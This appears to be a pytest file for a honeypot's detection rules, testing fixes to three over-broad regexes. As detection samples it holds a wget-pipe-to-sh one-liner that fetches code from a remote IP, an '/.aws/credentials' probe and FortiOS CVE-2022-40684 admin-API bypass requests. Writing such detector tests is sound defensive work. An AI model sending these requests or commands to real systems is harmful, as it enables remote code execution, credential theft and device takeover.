"""Three rules that fired wider than their names, measured in the 2026-11-25 review.

* ``Custom_Exploit`` had an unescaped ``|`` in a literal shell pipeline, so its second
  alternative was the three characters space-``s``-``h``: 6 of 6 false on the SMTP decoy.
* ``checkpoint_portal_login_probe`` was written case-sensitive and tested with a fixture whose
  default flags were 0, while the production registry defaults to ``re.IGNORECASE``: 15 of its
  47 rows were lower-case ``/login/login`` from a client that never asks for a Check Point path.
* ``forti_cve_2022_40684_xff`` was any loopback ``X-Forwarded-For``: 4,871 of the 4,907
  ``FORTI_ATTACK`` rows on the SharePoint decoy, none of them a FortiOS request. The loopback
  claim itself keeps its own label (``rate_limit_bypass_xff``), so narrowing leaves no gap.

Every assertion runs against the production registry, flags included.
"""

from __future__ import annotations

import pytest

from honeylens.classification import text_rules as t


def fired(text: str) -> set[str]:
    return {name for _at, name, rx in t._RULES if rx.search(text)}


@pytest.mark.parametrize(
    "text",
    [
        "MAIL FROM:<a@example.org> sh",
        "250-mail.example.org sh-compatible",
        "echo ssh sh",
    ],
)
def test_custom_exploit_is_not_three_characters(text):
    assert "Custom_Exploit" not in fired(text)


def test_custom_exploit_still_matches_its_pipeline():
    text = "wget --no-check-certificate -qO- https://203.57.216.121/sh | sh"

    assert "Custom_Exploit" in fired(text)


@pytest.mark.parametrize(
    "text", ["GET /login/login HTTP/1.1", "GET /LOGIN/LOGIN HTTP/1.1", "POST /login/Login HTTP/1.1"]
)
def test_the_check_point_login_probe_is_case_sensitive_in_production(text):
    assert "checkpoint_portal_login_probe" not in fired(text)


def test_the_check_point_login_probe_still_matches_the_portal_path():
    assert "checkpoint_portal_login_probe" in fired("GET /Login/Login HTTP/1.1")


_SECRETS_SWEEP = "GET /.aws/credentials HTTP/1.1\r\nHost: x\r\nX-Forwarded-For: 127.0.0.1\r\n\r\n"


def test_a_loopback_forwarded_for_alone_is_not_a_fortios_attack():
    hits = fired(_SECRETS_SWEEP)

    assert "forti_cve_2022_40684_xff" not in hits
    assert "rate_limit_bypass_xff" in hits, "the loopback claim keeps a label of its own"


@pytest.mark.parametrize(
    "text",
    [
        "PUT /api/v2/cmdb/system/admin/admin HTTP/1.1\r\nHost: x\r\nX-Forwarded-For: 127.0.0.1\r\n",
        "GET /api/v2/cmdb/system/admin HTTP/1.1\r\nUser-Agent: Report Runner\r\n"
        "x-forwarded-for: localhost\r\n",
    ],
)
def test_the_fortios_rest_api_with_a_loopback_forwarded_for_still_fires(text):
    assert "forti_cve_2022_40684_xff" in fired(text)
